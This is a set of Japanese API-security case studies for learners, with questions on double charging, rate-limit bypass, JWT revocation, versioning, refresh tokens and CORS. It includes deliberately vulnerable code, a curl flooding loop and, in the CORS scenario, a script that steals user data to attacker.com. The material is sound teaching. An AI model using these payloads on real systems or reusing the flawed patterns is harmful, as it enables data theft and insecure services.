# API Security & Reliability - ケーススタディ

## シナリオ1: 冪等性の欠如による2重課金

### 状況
決済APIで、ネットワーク不安定時に2重課金が発生しています。

**API仕様**
```python
@app.post("/api/payment")
def create_payment(user_id: int, amount: int):
    # 残高確認
    user = db.query("SELECT balance FROM users WHERE id = ?", user_id)
    if user.balance < amount:
        return {"error": "Insufficient balance"}

    # 決済処理
    transaction_id = process_payment(user_id, amount)

    # 残高減算
    db.execute("UPDATE users SET balance = balance - ? WHERE id = ?", amount, user_id)

    return {"transaction_id": transaction_id}
```

**問題の発生**
```
1. クライアントが決済リクエスト送信
2. サーバーが処理完了（残高減算）
3. レスポンス返信中にネットワーク切断
4. クライアントはタイムアウトと判断し、リトライ
5. サーバーが再度処理 → 2重課金
```

### 設問

1. **なぜ2重課金が発生するのか、冪等性の観点から説明してください。**

2. **Idempotency Keyを実装して、この問題を解決してください。具体的なコードを示してください。**

3. **Idempotency Keyの保存場所（Redis/DB）、有効期限、クリーンアップ戦略を設計してください。**

---

## シナリオ2: Rate Limiting突破による DoS攻撃

### 状況
Rate Limitingを実装したにも関わらず、大量リクエストでAPIがダウンしました。

**実装（Fixed Window）**
```python
@app.before_request
def rate_limit():
    user_id = request.headers.get("User-ID")
    key = f"rate_limit:{user_id}:{int(time.time() / 60)}"

    count = redis.incr(key)
    redis.expire(key, 60)

    if count > 100:
        abort(429, "Too Many Requests")
```

**攻撃パターン**
```bash
# 攻撃者が9:00:59から大量リクエスト
for i in {1..100}; do
    curl -H "User-ID: attacker" http://api.example.com/data &
done

# 9:01:00（カウンターリセット）から再度100リクエスト
for i in {1..100}; do
    curl -H "User-ID: attacker" http://api.example.com/data &
done

# → 2秒間で200リクエスト
```

### 設問

1. **なぜFixed Windowでは攻撃を防げないのか、ウィンドウ境界の問題を説明してください。**

2. **Sliding Windowに変更して、この問題を解決してください。具体的なコードを示してください。**

3. **以下の追加対策をそれぞれ評価してください。**
   - グローバルレート制限（全ユーザー合計で1000 req/min）
   - IP制限（同一IPから100 req/min）
   - CAPTCHA導入（レート超過時）
   - Exponential Backoff（リトライ間隔を指数的に増やす）

---

## シナリオ3: JWTの無効化ができない

### 状況
社員がログアウトした後も、盗まれたJWTトークンでAPIアクセスできてしまう問題が発生しています。

**JWT生成**
```python
@app.post("/api/login")
def login(username: str, password: str):
    user = authenticate(username, password)
    if not user:
        return {"error": "Invalid credentials"}

    # JWT生成（有効期限: 7日）
    token = jwt.encode({
        "user_id": user.id,
        "email": user.email,
        "exp": time.time() + 7*86400
    }, SECRET_KEY, algorithm="HS256")

    return {"token": token}
```

**ログアウト**
```python
@app.post("/api/logout")
def logout():
    # 何もしない（JWTはステートレスなので無効化できない）
    return {"message": "Logged out"}
```

**問題**:
- 社員が退職後も7日間トークンが有効
- トークンが漏洩しても無効化できない

### 設問

1. **なぜJWTは無効化できないのか、ステートレスの特性を説明してください。**

2. **以下の対策をそれぞれ評価してください。**
   - Blacklist（無効化されたトークンをRedisに保存）
   - Access Token（短期）+ Refresh Token（長期）
   - JTI（JWT ID）でトークンを一意に識別
   - Sessionに戻す

3. **Access Token（15分）+ Refresh Token（7日）を実装してください。具体的なコードを示してください。**

---

## シナリオ4: APIバージョニングの失敗

### 状況
APIの破壊的変更により、既存のモバイルアプリが動作しなくなりました。

**変更前**
```json
GET /api/user/123

{
  "id": 123,
  "name": "Alice"
}
```

**変更後**
```json
GET /api/user/123

{
  "id": 123,
  "first_name": "Alice",
  "last_name": "Smith"
}
```

**影響**:
- 旧バージョンのアプリが `name` フィールドを参照 → エラー
- 数万ユーザーがアプリを使えない

### 設問

1. **破壊的変更とは何か、具体例を3つ挙げてください。**

2. **適切なAPIバージョニング戦略を提案してください。以下の項目を含めてください。**
   - バージョニング方式（URL Path / Query Param / Header）
   - サポート期間（v1をいつまで維持するか）
   - 移行戦略（クライアントにどう通知するか）

3. **以下の変更は破壊的ですか、非破壊的ですか？理由も含めて答えてください。**
   - 新しいフィールドを追加（`age`フィールド追加）
   - 既存フィールドを削除（`name`削除）
   - フィールド名を変更（`name` → `first_name`）
   - デフォルト値を変更（`status`のデフォルトを "active" → "pending"）
   - 配列を返すAPIを、ページネーション付きオブジェクトに変更

---

## シナリオ5: Refresh Tokenの漏洩

### 状況
Refresh Tokenが漏洩し、攻撃者が無限にAccess Tokenを発行できる状態になっています。

**実装**
```python
@app.post("/api/refresh")
def refresh_token(refresh_token: str):
    # Refresh Token検証（Redisから取得）
    user_id = redis.get(f"refresh:{refresh_token}")
    if not user_id:
        return {"error": "Invalid refresh token"}

    # 新しいAccess Token発行
    access_token = jwt.encode({
        "user_id": user_id,
        "exp": time.time() + 900
    }, SECRET_KEY)

    return {"access_token": access_token}
```

**問題**:
- Refresh Tokenに有効期限がない
- 使い回しを検知できない

### 設問

1. **この実装のセキュリティ問題を3つ指摘してください。**

2. **Refresh Token Rotation（リフレッシュトークンローテーション）を実装してください。**
   - Refresh Token使用時に新しいRefresh Tokenを発行
   - 古いRefresh Tokenを無効化
   - 再利用を検知したら全トークンを無効化

3. **Device Binding（デバイス紐付け）を実装する場合、どのような情報を使いますか？セキュリティとプライバシーのトレードオフを考慮してください。**

---

## シナリオ6: CORS設定ミスによるXSS攻撃

### 状況
悪意のあるサイトから、ユーザーのAPIにリクエストを送信される攻撃が発生しています。

**CORS設定**
```python
@app.after_request
def add_cors_headers(response):
    response.headers["Access-Control-Allow-Origin"] = "*"
    response.headers["Access-Control-Allow-Credentials"] = "true"
    return response
```

**攻撃シナリオ**
```html
<!-- 攻撃者のサイト: evil.com -->
<script>
fetch('https://api.example.com/api/user/me', {
  credentials: 'include'  // Cookieを送信
}).then(r => r.json()).then(data => {
  // ユーザー情報を攻撃者のサーバーに送信
  fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify(data)
  });
});
</script>
```

### 設問

1. **なぜこの攻撃が成功するのか、CORSの仕組みを説明してください。**

2. **`Access-Control-Allow-Origin: *` と `Access-Control-Allow-Credentials: true` を同時に設定してはいけない理由を説明してください。**

3. **正しいCORS設定を実装してください。以下を考慮してください。**
   - 許可するOriginをホワイトリスト化
   - Credentialsの扱い
   - Preflight Requestへの対応

---

## 解答のヒント

各シナリオの解答では、以下の観点を含めて記述してください。

1. **根本原因**: 冪等性、Rate Limiting、JWT、CORSの仕組み
2. **トレードオフ**: 各解決策のメリット・デメリット
3. **セキュリティリスク**: 攻撃シナリオと対策
4. **実務での判断基準**: どの状況でどの手法を選ぶか

セキュリティは「実装して終わり」ではなく、継続的な改善が必要です。
